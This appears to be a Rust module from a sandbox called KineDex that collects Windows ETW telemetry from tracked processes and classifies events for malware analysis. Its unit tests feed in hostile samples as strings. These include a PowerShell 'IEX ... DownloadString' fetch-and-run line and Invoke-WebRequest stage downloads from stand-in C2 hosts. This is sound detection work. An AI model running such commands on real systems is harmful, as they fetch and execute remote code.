use kinedex_protocol::{EventKind, TelemetryEvent, TelemetrySource};

pub const GUID_KERNEL_PROCESS: &str = "22fb2cd6-0e7b-422b-a0c7-2fad1fd0e716";
pub const GUID_KERNEL_FILE: &str = "edd08927-9cc4-4e65-b970-c2560fb5c289";
pub const GUID_KERNEL_REGISTRY: &str = "70eb4f03-c1de-4f73-a051-33d13d5413bd";
pub const GUID_KERNEL_NETWORK: &str = "7dd42a49-5329-4832-8dfd-43d979153a88";
pub const GUID_DNS_CLIENT: &str = "1c95126e-7eea-49a9-a3fe-a378b03ddb4d";
pub const GUID_AMSI: &str = "2a576b87-09a7-520e-c21a-4942f0271d67";
pub const GUID_POWERSHELL: &str = "a0c1853b-5c40-4b15-8766-3cf1c58f985a";
pub const GUID_TASK_SCHEDULER: &str = "de7b24ea-73c8-4a09-985d-5bdadcfa9017";
pub const GUID_WMI_ACTIVITY: &str = "1418ef04-b0b4-4623-bf7e-d74ab47bbdaa";
pub const GUID_DOTNET_RUNTIME: &str = "e13c0d23-ccbc-4e12-931b-d9cc2eee27e4";

fn is_baseline_system_dll(summary: &str) -> bool {
    const BASELINE_DLLS: &[&str] = &[
        "ntdll.dll",
        "kernel32.dll",
        "kernelbase.dll",
        "ucrtbase.dll",
        "msvcrt.dll",
        "vcruntime140.dll",
        "wow64.dll",
        "wow64cpu.dll",
        "wow64win.dll",
    ];
    let first = summary.split('|').next().unwrap_or(summary).trim();
    let file_name = first
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(first)
        .to_ascii_lowercase();
    BASELINE_DLLS.contains(&file_name.as_str())
}

/// Extract printable UTF-16LE strings (>= 3 ASCII chars) from raw ETW `UserData`.
pub fn parse_etw_utf16_strings(payload: &[u8]) -> Vec<String> {
    let mut out = Vec::new();
    for start_offset in [0usize, 1usize] {
        let Some(slice) = payload.get(start_offset..) else {
            continue;
        };
        let mut cur = Vec::new();
        for pair in slice.as_chunks::<2>().0 {
            if (0x20..=0x7e).contains(&pair[0]) && pair[1] == 0 {
                if cur.len() < 256 {
                    cur.push(pair[0]);
                }
            } else {
                if cur.len() >= 3
                    && let Ok(s) = std::str::from_utf8(&cur)
                {
                    let candidate = s.trim().to_string();
                    if candidate.len() >= 3 && !out.contains(&candidate) {
                        out.push(candidate);
                        if out.len() >= 16 {
                            return out;
                        }
                    }
                }
                cur.clear();
            }
        }
        if cur.len() >= 3
            && let Ok(s) = std::str::from_utf8(&cur)
        {
            let candidate = s.trim().to_string();
            if candidate.len() >= 3 && !out.contains(&candidate) {
                out.push(candidate);
            }
        }
        if !out.is_empty() {
            break;
        }
    }
    out
}

/// Map a real-time ETW provider record into KineDex's canonical `TelemetryEvent`.
pub fn classify_etw_event(
    provider_guid: &str,
    event_id: u16,
    pid: u32,
    payload: &[u8],
) -> Option<TelemetryEvent> {
    let guid = provider_guid.trim_matches(['{', '}']).to_ascii_lowercase();
    let strings = parse_etw_utf16_strings(payload);
    let summary = if strings.is_empty() {
        format!("etw-event id={event_id} pid={pid} ({}B)", payload.len())
    } else {
        strings.join(" | ")
    };

    let (kind, detail) = match guid.as_str() {
        GUID_KERNEL_PROCESS => match event_id {
            // ProcessStart (1)
            1 => (EventKind::ProcessStart, summary),
            // ProcessStop (2) emitted with non-plain prefix so VespDex start-GUID uniqueness holds
            2 => (
                EventKind::ProcessStart,
                format!("process-stop: pid={pid} {summary}"),
            ),
            // ImageLoad (5) excluding standard OS baseline CRT DLL noise
            5 if !strings.is_empty() && !is_baseline_system_dll(&summary) => {
                (EventKind::ProcessStart, format!("image-load: {summary}"))
            }
            _ => return None,
        },
        GUID_KERNEL_FILE => match event_id {
            // Create / Write / Rename (12, 16, 19, 30)
            12 | 16 | 19 | 30 => (EventKind::FileWrite, summary),
            _ => return None,
        },
        GUID_KERNEL_REGISTRY => match event_id {
            // SetValueKey / CreateKey (1, 5)
            1 | 5 => (EventKind::RegistryWrite, summary),
            _ => return None,
        },
        GUID_KERNEL_NETWORK => match event_id {
            // TCP/UDP Connect / Send (10, 12, 15, 26)
            10 | 12 | 15 | 26 => (EventKind::NetworkConnection, summary),
            _ => return None,
        },
        GUID_DNS_CLIENT => match event_id {
            // QueryCompleted / QueryInitiated (3006, 3008, 3020)
            3006 | 3008 | 3020 => (EventKind::DnsQuery, strings.into_iter().next()?),
            _ => return None,
        },
        GUID_AMSI => match event_id {
            // AmsiScanBuffer (1101)
            1101 if !strings.is_empty() => {
                (EventKind::ProcessStart, format!("amsi-scan: {summary}"))
            }
            _ => return None,
        },
        GUID_POWERSHELL => match event_id {
            // ModuleLogging (4103)
            4103 if !strings.is_empty() => {
                (EventKind::ProcessStart, format!("ps-module: {summary}"))
            }
            // ScriptBlockLogging (4104)
            4104 if !strings.is_empty() => (
                EventKind::ProcessStart,
                format!("ps-scriptblock: {summary}"),
            ),
            _ => return None,
        },
        GUID_TASK_SCHEDULER => match event_id {
            // Task Registered (106), Task Updated (140), Action Started (200)
            106 | 140 | 200 if !strings.is_empty() => (
                EventKind::ProcessStart,
                format!("task-scheduler: id={event_id} {summary}"),
            ),
            _ => return None,
        },
        GUID_WMI_ACTIVITY => match event_id {
            // Provider Load (5857), Query/Operation (5858), Permanent Event Consumer Binding (5861)
            5857 | 5858 | 5861 if !strings.is_empty() => (
                EventKind::ProcessStart,
                format!("wmi-activity: id={event_id} {summary}"),
            ),
            _ => return None,
        },
        GUID_DOTNET_RUNTIME => match event_id {
            // MethodLoad (143), LoaderModuleLoad (152), LoaderAssemblyLoad (154)
            143 | 152 | 154 if !strings.is_empty() => (
                EventKind::ProcessStart,
                format!("dotnet-etw: id={event_id} {summary}"),
            ),
            _ => return None,
        },
        _ => return None,
    };

    let mut ev = TelemetryEvent::new_now(kind, detail, TelemetrySource::GuestEtw);
    ev.pid = Some(pid);
    Some(ev)
}

#[cfg(windows)]
#[allow(unsafe_code)]
mod win_etw {
    use super::{
        GUID_AMSI, GUID_DNS_CLIENT, GUID_DOTNET_RUNTIME, GUID_KERNEL_FILE, GUID_KERNEL_NETWORK,
        GUID_KERNEL_PROCESS, GUID_KERNEL_REGISTRY, GUID_POWERSHELL, GUID_TASK_SCHEDULER,
        GUID_WMI_ACTIVITY, classify_etw_event,
    };
    use kinedex_protocol::TelemetryEvent;
    use std::collections::HashSet;
    use std::ffi::c_void;
    use std::sync::{Arc, Mutex};
    use std::thread::JoinHandle;
    use tokio::sync::mpsc;
    use windows::Win32::Foundation::{ERROR_SUCCESS, WIN32_ERROR};
    use windows::Win32::System::Diagnostics::Etw::{
        CONTROLTRACE_HANDLE, CloseTrace, ControlTraceW, ENABLE_TRACE_PARAMETERS,
        EVENT_CONTROL_CODE_ENABLE_PROVIDER, EVENT_RECORD, EVENT_TRACE_CONTROL_STOP,
        EVENT_TRACE_LOGFILEW, EVENT_TRACE_PROPERTIES, EVENT_TRACE_REAL_TIME_MODE, EnableTraceEx2,
        OpenTraceW, PROCESS_TRACE_MODE_EVENT_RECORD, PROCESS_TRACE_MODE_REAL_TIME,
        PROCESSTRACE_HANDLE, ProcessTrace, StartTraceW, WNODE_FLAG_TRACED_GUID,
    };
    use windows::core::{GUID, PCWSTR, PWSTR};

    const TRACE_LEVEL_INFORMATION: u8 = 4;

    struct EtwCallbackContext {
        tracked_pids: Arc<Mutex<HashSet<u32>>>,
        ev_tx: mpsc::Sender<TelemetryEvent>,
    }

    pub struct EtwSessionHandle {
        session_name_wide: Vec<u16>,
        control_handle: CONTROLTRACE_HANDLE,
        trace_handle: PROCESSTRACE_HANDLE,
        worker: Option<JoinHandle<()>>,
        ctx_ptr: *mut EtwCallbackContext,
    }

    // SAFETY: Handles and worker thread are synchronized during Drop shutdown.
    unsafe impl Send for EtwSessionHandle {}
    // SAFETY: No shared unsynchronized mutation occurs outside Drop.
    unsafe impl Sync for EtwSessionHandle {}

    impl Drop for EtwSessionHandle {
        fn drop(&mut self) {
            let mut props_buf = vec![0u8; props_alloc_bytes()];
            // SAFETY: Stops active ETW session cleanly and joins consumer thread before freeing context.
            unsafe {
                let props = props_buf.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>();
                (*props).Wnode.BufferSize = props_buf.len() as u32;
                let _ = ControlTraceW(
                    self.control_handle,
                    PCWSTR(self.session_name_wide.as_ptr()),
                    props,
                    EVENT_TRACE_CONTROL_STOP,
                );
                let _ = CloseTrace(self.trace_handle);
            }
            if let Some(worker) = self.worker.take() {
                let _ = worker.join();
            }
            if !self.ctx_ptr.is_null() {
                // SAFETY: Consumer thread has joined above, so `ctx_ptr` is exclusively owned.
                unsafe {
                    drop(Box::from_raw(self.ctx_ptr));
                }
                self.ctx_ptr = std::ptr::null_mut();
            }
        }
    }

    fn props_alloc_bytes() -> usize {
        std::mem::size_of::<EVENT_TRACE_PROPERTIES>() + 1024
    }

    fn guid_from_str(s: &str) -> GUID {
        let hex: String = s.chars().filter(|c| c.is_ascii_hexdigit()).collect();
        if hex.len() != 32 {
            return GUID::zeroed();
        }
        let d1 = u32::from_str_radix(&hex[0..8], 16).unwrap_or(0);
        let d2 = u16::from_str_radix(&hex[8..12], 16).unwrap_or(0);
        let d3 = u16::from_str_radix(&hex[12..16], 16).unwrap_or(0);
        let mut d4 = [0u8; 8];
        for i in 0..8 {
            d4[i] = u8::from_str_radix(&hex[16 + i * 2..18 + i * 2], 16).unwrap_or(0);
        }
        GUID::from_values(d1, d2, d3, d4)
    }

    fn format_guid(g: &GUID) -> String {
        format!(
            "{:08x}-{:04x}-{:04x}-{:02x}{:02x}-{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}",
            g.data1,
            g.data2,
            g.data3,
            g.data4[0],
            g.data4[1],
            g.data4[2],
            g.data4[3],
            g.data4[4],
            g.data4[5],
            g.data4[6],
            g.data4[7]
        )
    }

    unsafe extern "system" fn event_record_callback(record_ptr: *mut EVENT_RECORD) {
        if record_ptr.is_null() {
            return;
        }
        // SAFETY: ETW invokes this callback with a valid `EVENT_RECORD` and our `EtwCallbackContext`.
        unsafe {
            let record = &*record_ptr;
            if record.UserContext.is_null() {
                return;
            }
            let ctx = &*record.UserContext.cast::<EtwCallbackContext>();
            let pid = record.EventHeader.ProcessId;
            let tracked = ctx
                .tracked_pids
                .lock()
                .map(|set| set.contains(&pid))
                .unwrap_or(false);
            if !tracked {
                return;
            }
            let prov = format_guid(&record.EventHeader.ProviderId);
            let ev_id = record.EventHeader.EventDescriptor.Id;
            let payload = if !record.UserData.is_null() && record.UserDataLength > 0 {
                std::slice::from_raw_parts(
                    record.UserData.cast::<u8>(),
                    usize::from(record.UserDataLength),
                )
            } else {
                &[]
            };
            if let Some(ev) = classify_etw_event(&prov, ev_id, pid, payload) {
                let _ = ctx.ev_tx.try_send(ev);
            }
        }
    }

    pub fn start_etw_monitor(
        session_name: &str,
        tracked_pids: Arc<Mutex<HashSet<u32>>>,
        ev_tx: mpsc::Sender<TelemetryEvent>,
    ) -> Option<EtwSessionHandle> {
        let session_wide: Vec<u16> = session_name
            .encode_utf16()
            .chain(std::iter::once(0))
            .collect();
        let mut props_buf = vec![0u8; props_alloc_bytes()];
        let mut control_handle = CONTROLTRACE_HANDLE::default();

        // SAFETY: Allocates sized `EVENT_TRACE_PROPERTIES`, starts real-time trace session, enables 5 providers.
        unsafe {
            let props = props_buf.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>();
            (*props).Wnode.BufferSize = props_buf.len() as u32;
            (*props).Wnode.Flags = WNODE_FLAG_TRACED_GUID;
            (*props).Wnode.ClientContext = 1;
            (*props).LogFileMode = EVENT_TRACE_REAL_TIME_MODE;
            (*props).LoggerNameOffset = std::mem::size_of::<EVENT_TRACE_PROPERTIES>() as u32;

            // Stop any stale session with the same name first.
            let _ = ControlTraceW(
                CONTROLTRACE_HANDLE::default(),
                PCWSTR(session_wide.as_ptr()),
                props,
                EVENT_TRACE_CONTROL_STOP,
            );

            props_buf.fill(0);
            let props = props_buf.as_mut_ptr().cast::<EVENT_TRACE_PROPERTIES>();
            (*props).Wnode.BufferSize = props_buf.len() as u32;
            (*props).Wnode.Flags = WNODE_FLAG_TRACED_GUID;
            (*props).Wnode.ClientContext = 1;
            (*props).LogFileMode = EVENT_TRACE_REAL_TIME_MODE;
            (*props).LoggerNameOffset = std::mem::size_of::<EVENT_TRACE_PROPERTIES>() as u32;

            let err = StartTraceW(
                &raw mut control_handle,
                PCWSTR(session_wide.as_ptr()),
                props,
            );
            if err != ERROR_SUCCESS {
                tracing::warn!(
                    session = session_name,
                    code = err.0,
                    "ETW StartTraceW unavailable (requires Administrator/PerfLogUsers); continuing with Win32 monitors"
                );
                return None;
            }

            let params = ENABLE_TRACE_PARAMETERS {
                Version: 2,
                ..Default::default()
            };
            for guid_str in [
                GUID_KERNEL_PROCESS,
                GUID_KERNEL_FILE,
                GUID_KERNEL_REGISTRY,
                GUID_KERNEL_NETWORK,
                GUID_DNS_CLIENT,
                GUID_AMSI,
                GUID_POWERSHELL,
                GUID_TASK_SCHEDULER,
                GUID_WMI_ACTIVITY,
                GUID_DOTNET_RUNTIME,
            ] {
                let guid = guid_from_str(guid_str);
                let _ = EnableTraceEx2(
                    control_handle,
                    &raw const guid,
                    EVENT_CONTROL_CODE_ENABLE_PROVIDER.0,
                    TRACE_LEVEL_INFORMATION,
                    u64::MAX,
                    0,
                    0,
                    Some(&raw const params),
                );
            }

            let ctx_ptr = Box::into_raw(Box::new(EtwCallbackContext {
                tracked_pids,
                ev_tx,
            }));
            let mut name_mut = session_wide.clone();
            let mut logfile = EVENT_TRACE_LOGFILEW {
                LoggerName: PWSTR(name_mut.as_mut_ptr()),
                Context: ctx_ptr.cast::<c_void>(),
                ..Default::default()
            };
            logfile.Anonymous1.ProcessTraceMode =
                PROCESS_TRACE_MODE_REAL_TIME | PROCESS_TRACE_MODE_EVENT_RECORD;
            logfile.Anonymous2.EventRecordCallback = Some(event_record_callback);

            let trace_handle = OpenTraceW(&raw mut logfile);
            if trace_handle.Value == u64::MAX {
                let _ = ControlTraceW(
                    control_handle,
                    PCWSTR(session_wide.as_ptr()),
                    props,
                    EVENT_TRACE_CONTROL_STOP,
                );
                drop(Box::from_raw(ctx_ptr));
                tracing::warn!("ETW OpenTraceW failed; falling back to Win32 monitors");
                return None;
            }

            let handle_copy = trace_handle;
            let worker = std::thread::Builder::new()
                .name("kinedex-etw".to_string())
                .spawn(move || {
                    let handles = [handle_copy];
                    let res = ProcessTrace(&handles, None, None);
                    if res != WIN32_ERROR(0) {
                        tracing::debug!(code = res.0, "ETW ProcessTrace exited");
                    }
                })
                .ok()?;

            Some(EtwSessionHandle {
                session_name_wide: session_wide,
                control_handle,
                trace_handle,
                worker: Some(worker),
                ctx_ptr,
            })
        }
    }
}

#[cfg(not(windows))]
mod win_etw {
    use kinedex_protocol::TelemetryEvent;
    use std::collections::HashSet;
    use std::sync::{Arc, Mutex};
    use tokio::sync::mpsc;

    pub struct EtwSessionHandle;

    pub fn start_etw_monitor(
        _session_name: &str,
        _tracked_pids: Arc<Mutex<HashSet<u32>>>,
        _ev_tx: mpsc::Sender<TelemetryEvent>,
    ) -> Option<EtwSessionHandle> {
        None
    }
}

pub use win_etw::{EtwSessionHandle, start_etw_monitor};

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashSet;
    use std::sync::{Arc, Mutex};
    use tokio::sync::mpsc;

    fn utf16_bytes(s: &str) -> Vec<u8> {
        let mut out = Vec::new();
        for u in s.encode_utf16() {
            out.extend_from_slice(&u.to_le_bytes());
        }
        out.extend_from_slice(&[0, 0]);
        out
    }

    #[test]
    fn parses_etw_utf16_strings_and_classifies_all_five_providers() {
        let mut proc_payload = vec![0u8; 8];
        proc_payload.extend_from_slice(&utf16_bytes(r"C:\Sandbox\evil.exe"));
        let ev_proc = classify_etw_event(GUID_KERNEL_PROCESS, 1, 1234, &proc_payload).unwrap();
        assert_eq!(ev_proc.kind, EventKind::ProcessStart);
        assert_eq!(ev_proc.origin, TelemetrySource::GuestEtw);
        assert_eq!(ev_proc.pid, Some(1234));
        assert!(ev_proc.detail.contains("evil.exe"));

        let file_ev = classify_etw_event(
            GUID_KERNEL_FILE,
            12,
            1234,
            &utf16_bytes(r"C:\Temp\drop.dll"),
        )
        .unwrap();
        assert_eq!(file_ev.kind, EventKind::FileWrite);

        let reg_ev = classify_etw_event(
            GUID_KERNEL_REGISTRY,
            1,
            1234,
            &utf16_bytes(r"\REGISTRY\USER\Run\Persist"),
        )
        .unwrap();
        assert_eq!(reg_ev.kind, EventKind::RegistryWrite);

        let net_ev = classify_etw_event(
            GUID_KERNEL_NETWORK,
            10,
            1234,
            &utf16_bytes("192.168.56.1:443"),
        )
        .unwrap();
        assert_eq!(net_ev.kind, EventKind::NetworkConnection);

        let dns_ev = classify_etw_event(
            GUID_DNS_CLIENT,
            3006,
            1234,
            &utf16_bytes("c2.kinedex-test.local"),
        )
        .unwrap();
        assert_eq!(dns_ev.kind, EventKind::DnsQuery);
        assert_eq!(dns_ev.detail, "c2.kinedex-test.local");

        assert!(
            classify_etw_event(
                GUID_KERNEL_PROCESS,
                5,
                1234,
                &utf16_bytes(r"C:\Windows\System32\ntdll.dll"),
            )
            .is_none()
        );
        let img_ev = classify_etw_event(
            GUID_KERNEL_PROCESS,
            5,
            1234,
            &utf16_bytes(r"C:\Temp\amsi_bypass_sideload.dll"),
        )
        .unwrap();
        assert_eq!(img_ev.kind, EventKind::ProcessStart);
        assert!(img_ev.detail.starts_with("image-load:"));

        let amsi_ev = classify_etw_event(
            GUID_AMSI,
            1101,
            1234,
            &utf16_bytes("IEX (New-Object Net.WebClient).DownloadString('http://evil/s')"),
        )
        .unwrap();
        assert_eq!(amsi_ev.kind, EventKind::ProcessStart);
        assert!(amsi_ev.detail.starts_with("amsi-scan:"));

        let ps_mod_ev = classify_etw_event(
            GUID_POWERSHELL,
            4103,
            1234,
            &utf16_bytes("CommandInvocation(Invoke-WebRequest): http://c2.invalid/stage"),
        )
        .unwrap();
        assert_eq!(ps_mod_ev.kind, EventKind::ProcessStart);
        assert!(ps_mod_ev.detail.starts_with("ps-module:"));

        let ps_ev = classify_etw_event(
            GUID_POWERSHELL,
            4104,
            1234,
            &utf16_bytes("Invoke-WebRequest http://c2.invalid/stage2.ps1"),
        )
        .unwrap();
        assert_eq!(ps_ev.kind, EventKind::ProcessStart);
        assert!(ps_ev.detail.starts_with("ps-scriptblock:"));

        let stop_ev =
            classify_etw_event(GUID_KERNEL_PROCESS, 2, 1234, &utf16_bytes("sample.exe")).unwrap();
        assert_eq!(stop_ev.kind, EventKind::ProcessStart);
        assert!(stop_ev.detail.starts_with("process-stop: pid=1234"));

        let task_ev = classify_etw_event(
            GUID_TASK_SCHEDULER,
            106,
            1234,
            &utf16_bytes("\\Microsoft\\Windows\\UpdateTask | powershell.exe"),
        )
        .unwrap();
        assert_eq!(task_ev.kind, EventKind::ProcessStart);
        assert!(task_ev.detail.starts_with("task-scheduler: id=106"));
        assert!(!task_ev.is_plain_process_start());

        let wmi_ev = classify_etw_event(
            GUID_WMI_ACTIVITY,
            5861,
            1234,
            &utf16_bytes("CommandLineEventConsumer=EvilConsumer"),
        )
        .unwrap();
        assert_eq!(wmi_ev.kind, EventKind::ProcessStart);
        assert!(wmi_ev.detail.starts_with("wmi-activity: id=5861"));
        assert!(!wmi_ev.is_plain_process_start());

        let clr_ev = classify_etw_event(
            GUID_DOTNET_RUNTIME,
            154,
            1234,
            &utf16_bytes("InMemoryPayload, Version=1.0.0.0"),
        )
        .unwrap();
        assert_eq!(clr_ev.kind, EventKind::ProcessStart);
        assert!(clr_ev.detail.starts_with("dotnet-etw: id=154"));
        assert!(!clr_ev.is_plain_process_start());
    }

    #[test]
    fn start_etw_monitor_falls_back_gracefully_without_panic() {
        let pids = Arc::new(Mutex::new(HashSet::from([std::process::id()])));
        let (tx, _rx) = mpsc::channel(8);
        let _handle: Option<EtwSessionHandle> = start_etw_monitor("KineDex-UnitTest-ETW", pids, tx);
    }
}
